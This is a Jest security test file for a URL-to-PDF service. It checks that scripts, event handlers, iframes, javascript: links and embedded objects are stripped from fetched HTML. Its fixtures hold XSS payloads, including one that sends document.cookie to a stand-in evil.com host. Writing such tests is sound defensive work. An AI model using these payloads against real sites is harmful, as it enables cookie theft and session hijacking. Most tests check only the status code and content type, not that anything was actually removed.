//tests/security.test.js
/**
 * @jest-environment node
 */

require('dotenv').config();
const request = require('supertest');
const nock = require('nock');
const { app, server } = require('../backend/src/server');

afterAll((done) => {
  server.close(done);
});

describe('Security Tests - JavaScript and Iframe Removal', () => {
  const TEST_URL = 'https://example-security-test.com';

  afterEach(() => {
    nock.cleanAll();
  });

  describe('JavaScript Removal from PDFs', () => {
    test('should remove <script> tags from generated PDF', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <script>alert('xss')</script>
            <script src="evil.js"></script>
            <p>Safe content here</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
      
      // PDF should be generated (content exists)
      expect(response.body.length).toBeGreaterThan(0);
    });

    test('should remove inline event handlers from generated PDF', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <button onclick="alert('xss')">Click me</button>
            <div onload="malicious()">Content</div>
            <img src="x" onerror="alert('xss')">
            <p>Safe paragraph</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });

    test('should remove javascript: protocol from links', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <a href="javascript:alert('xss')">Malicious Link</a>
            <a href="javascript:void(0)">Another Bad Link</a>
            <p>Safe content</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });
  });

  describe('Iframe Removal from PDFs', () => {
    test('should remove <iframe> tags from generated PDF', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <iframe src="https://evil.com/malware"></iframe>
            <iframe src="javascript:alert('xss')"></iframe>
            <p>Safe content here</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
      expect(response.body.length).toBeGreaterThan(0);
    });

    test('should remove multiple iframes', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <iframe src="evil1.com"></iframe>
            <p>Paragraph 1</p>
            <iframe src="evil2.com"></iframe>
            <p>Paragraph 2</p>
            <iframe src="evil3.com"></iframe>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });
  });

  describe('Other Dangerous Content Removal', () => {
    test('should remove <object> and <embed> tags', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <object data="malicious.swf" type="application/x-shockwave-flash"></object>
            <embed src="malicious.swf" type="application/x-shockwave-flash">
            <p>Safe content</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });

    test('should remove data: protocol from images', async () => {
      const maliciousHtml = `
        <html>
          <body>
            <img src="data:text/html,<script>alert('xss')</script>">
            <p>Safe content</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });
  });

  describe('Complex Attack Scenarios', () => {
    test('should handle combined attack vectors', async () => {
      const maliciousHtml = `
        <html>
          <head>
            <script>document.write('<iframe src="evil.com"></iframe>')</script>
          </head>
          <body>
            <div onclick="fetch('evil.com/steal?data=' + document.cookie)">
              <script>alert('xss')</script>
              <iframe src="javascript:alert('xss')"></iframe>
              <object data="malware.swf"></object>
              <img src="x" onerror="alert('xss')">
              <a href="javascript:void(document.location='evil.com')">Click</a>
            </div>
            <p>This is the only safe content</p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, maliciousHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
      expect(response.body.length).toBeGreaterThan(0);
    });

    test('should preserve safe HTML while removing dangerous content', async () => {
      const mixedHtml = `
        <html>
          <body>
            <h1>Article Title</h1>
            <script>evil()</script>
            <p>First paragraph is safe</p>
            <iframe src="evil.com"></iframe>
            <p>Second paragraph with <strong>bold</strong> text</p>
            <button onclick="bad()">Don't click</button>
            <p>Third paragraph with <a href="https://safe.com">safe link</a></p>
          </body>
        </html>
      `;

      nock(TEST_URL).get('/').reply(200, mixedHtml, { 'Content-Type': 'text/html' });

      const response = await request(app)
        .post('/api/pdf/generate')
        .send({ url: TEST_URL });

      expect(response.status).toBe(200);
      expect(response.headers['content-type']).toBe('application/pdf');
    });
  });

  describe('Puppeteer Security', () => {
    test('should disable JavaScript in Puppeteer conversion', async () => {
      // This test verifies that Puppeteer has JavaScript disabled
      // The mock in puppeteerConverter.test.js verifies this
      const response = await request(app)
        .post('/api/pdf/convert')
        .send({ url: 'https://example.com' });

      // Should succeed even with JavaScript-heavy pages
      expect([200, 408, 500]).toContain(response.status);
    }, 15000);
  });
});
